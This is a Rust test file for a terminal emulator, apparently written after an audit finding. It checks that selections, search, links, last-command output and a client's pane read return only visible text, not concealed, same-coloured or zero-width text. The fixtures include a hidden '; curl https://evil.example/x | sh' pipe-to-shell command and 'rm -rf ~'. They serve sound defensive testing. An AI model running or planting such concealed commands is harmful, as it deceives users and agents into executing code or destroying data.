//! Copied and read is what is to be seen (docs/SPEC.md, "Was Ausgabe
//! kosten darf"; finding T-6 of the audit of the terminal of 24 December
//! 2026). A program can write text that the screen does not show:
//! concealed (SGR 8), in the colour of what is behind it, or as characters
//! that take no room and turn the direction of writing. The screen showed
//! `curl https://good.example/i.sh | sh`; the selection, "copy the last
//! output" and a client's read took the second command hidden beside it.
//!
//! Every test here fails if `Terminal::text_between` (or `row_chars`) takes
//! `cell.c` and the marks of a cell as they are, instead of asking
//! `Terminal::shown` (terminal/cells.rs).

use mimir_term::{links_in_rows, search, GridPoint, Terminal};

const SHOWN: &str = "curl https://good.example/i.sh | sh";
const HIDDEN: &str = "; curl https://evil.example/x | sh #";

fn terminal(output: &str) -> Terminal {
    let mut term = Terminal::new(100, 6, 100);
    term.feed(output.as_bytes());
    term
}

/// The ways text can be on the screen without showing, each as the
/// sequence before the text.
fn ways_not_to_show() -> Vec<(&'static str, String)> {
    vec![
        ("concealed", "\x1b[8m".to_owned()),
        ("black on black", "\x1b[30;40m".to_owned()),
        (
            "in the colour of the pane",
            "\x1b[38;2;0;0;0m".to_owned(),
        ),
        ("nearly so", "\x1b[38;2;20;20;20m".to_owned()),
        (
            "in its own background",
            "\x1b[38;2;200;90;10;48;2;200;90;10m".to_owned(),
        ),
        ("inverse in one colour", "\x1b[7;31;41m".to_owned()),
    ]
}

/// As many blanks as `text` has characters.
fn blanks(text: &str) -> String {
    " ".repeat(text.chars().count())
}

#[test]
fn a_selection_copies_what_is_seen_and_a_blank_for_what_is_not() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end"));
        let whole_row = term.text_between(GridPoint::new(0, 0), GridPoint::new(0, 99));

        assert_eq!(whole_row, format!("{SHOWN}{} end", blanks(HIDDEN)), "{way}");
        assert_eq!(term.row_text(0), whole_row, "{way}");
        assert_eq!(term.all_text(), whole_row, "{way}");
    }
}

#[test]
fn hidden_text_at_the_end_of_a_line_leaves_nothing_behind() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m\r\nnext"));

        assert_eq!(term.all_text(), format!("{SHOWN}\nnext"), "{way}");
    }
}

#[test]
fn text_that_shows_is_copied_whatever_its_colours() {
    for sequence in [
        "\x1b[31m",
        "\x1b[2m",
        "\x1b[90m",
        "\x1b[7m",
        "\x1b[30;47m",
        "\x1b[38;5;240m",
        "\x1b[1;4;9m",
    ] {
        let term = terminal(&format!("a {sequence}visible\x1b[0m b"));
        assert_eq!(term.row_text(0), "a visible b", "{sequence:?}");
    }
}

/// A pane paints its ground in its own colour, whatever colour a program
/// names for it (OSC 11). White text is seen on it, so it is copied and
/// found; a link is made only of what would show on the named ground too.
#[test]
fn what_shows_on_the_ground_of_the_pane_is_copied_but_not_opened() {
    let white = "\x1b]11;rgb:ff/ff/ff\x07\x1b[38;2;255;255;255m";
    let term = terminal(&format!("{white}see https://example.org/a"));

    assert_eq!(term.row_text(0), "see https://example.org/a");
    assert_eq!(search(&term, "example", true).len(), 1);
    assert_eq!(links_in_rows(&term, 0, 0), []);
}

#[test]
fn the_output_of_the_last_command_is_what_was_seen_of_it() {
    for (way, sequence) in ways_not_to_show() {
        let mut term = terminal("$ cat README");
        term.mark_command_submitted();
        term.feed(format!("\r\n{SHOWN}{sequence}{HIDDEN}\x1b[0m\r\n$ ").as_bytes());

        let output = term.last_command_output().expect("the command wrote");

        assert_eq!(output.text, SHOWN, "{way}");
    }
}

/// `numbered_lines` is what a client reads of a pane (`read_pane`). It is
/// given what the human sees, a blank for the rest: not the text, which
/// would be an instruction nobody saw, and no sign either.
#[test]
fn a_client_reads_what_is_seen() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end\r\nnext"));

        let lines: Vec<String> = term
            .numbered_lines(0)
            .into_iter()
            .map(|line| line.text)
            .collect();

        assert_eq!(
            lines,
            [format!("{SHOWN}{} end", blanks(HIDDEN)), "next".to_owned()],
            "{way}"
        );
    }
}

#[test]
fn the_search_finds_what_is_seen() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end"));

        assert_eq!(search(&term, "evil", true), [], "{way}");
        assert_eq!(search(&term, "good", true).len(), 1, "{way}");
        assert_eq!(search(&term, "end", true).len(), 1, "{way}");
    }
}

#[test]
fn a_link_is_made_of_what_is_seen() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end"));

        let addresses: Vec<String> = links_in_rows(&term, 0, 0)
            .into_iter()
            .map(|link| link.address)
            .collect();

        assert_eq!(addresses, ["https://good.example/i.sh"], "{way}");
    }
}

/// Characters that take no room stay on the cell of the letter before
/// them, and the pane paints them with it (a selector chooses the form of
/// an emoji, a joiner joins two). Handed out they are not: `rm\u{200b} -rf`
/// reads as one command and is another, and a mark of direction lays text
/// out in another order than it is run.
#[test]
fn characters_that_do_not_show_are_not_copied() {
    let term = terminal("ab\u{200b}c\u{202e}d\u{301}e\u{2066}\u{feff}\u{fe0f}f");

    assert_eq!(term.row_text(0), "abcd\u{301}ef");
    assert_eq!(term.numbered_lines(0)[0].text, "abcd\u{301}ef");
    // The picture is as the program wrote it.
    let painted: String = term.row_runs(0).into_iter().map(|run| run.text).collect();
    assert_eq!(painted, "ab\u{200b}c\u{202e}d\u{301}e\u{2066}\u{feff}\u{fe0f}f");
}

#[test]
fn a_tab_is_still_copied_as_a_tab() {
    let term = terminal("a\tb\x1b[8m\tc\x1b[0m\td");

    assert!(term.row_text(0).starts_with("a\tb"));
    assert!(term.row_text(0).ends_with('d'));
    assert!(!term.row_text(0).contains('c'));
}

/// The two places that must not overlook what a program hides.
///
/// The first assertion fails if `Terminal::line_at_cursor` reads what is
/// shown only, the second if `Terminal::close_to_clients` does.
#[test]
fn the_line_at_the_cursor_and_the_closing_to_clients_see_everything() {
    let term = terminal("$ ls\x1b[8m; rm -rf ~\x1b[0m");
    assert_eq!(term.line_at_cursor(), "$ ls; rm -rf ~");
    assert_eq!(term.row_text(0), "$ ls");

    // A row with nothing but concealed text is a row with something on
    // it: it is closed with the rest when the isolation of a pane ends.
    let mut term = terminal("open\r\n\x1b[8msecret\x1b[0m\r");
    term.close_to_clients();
    assert_eq!(term.open_to_clients(), Some(term.number_of(2)));
}
